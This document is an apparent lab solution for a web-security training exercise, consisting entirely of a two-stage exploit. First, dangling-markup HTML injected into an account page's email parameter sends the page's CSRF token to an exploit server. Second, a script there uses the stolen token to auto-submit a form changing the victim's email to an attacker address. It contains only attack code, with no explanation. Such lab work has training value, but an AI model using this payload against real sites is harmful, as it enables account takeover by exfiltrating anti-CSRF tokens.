# Stage 1
location = `${academyserver}my-account?email=blah@blah"><button class=button formaction=${exploitserver} formmethod=get type=submit>Click me</button>`;


# Stage 2 : 
<body>
<script>
const academyFrontend = "https://0a9f00ed038b06ba801803e1004100b4.web-security-academy.net/";
const exploitServer = "https://exploit-0a03002803c0062d800a024901ec002f.exploit-server.net/exploit";

const url = new URL(location);
const csrf = url.searchParams.get('csrf');

if (csrf) {
    const form = document.createElement('form');
    const email = document.createElement('input');
    const token = document.createElement('input');

    token.name = 'csrf';
    token.value = csrf;

    email.name = 'email';
    email.value = 'hacker@evil-user.net';

    form.method = 'post';
    form.action = `${academyFrontend}my-account/change-email`;

    form.append(email);
    form.append(token);

    document.documentElement.append(form);
    form.submit();

} else {
    location = `${academyFrontend}my-account?email=blah@blah%22%3E%3Cbutton+class=button%20formaction=${exploitServer}%20formmethod=get%20type=submit%3EClick%20me%3C/button%3E`;
}
</script>
</body>
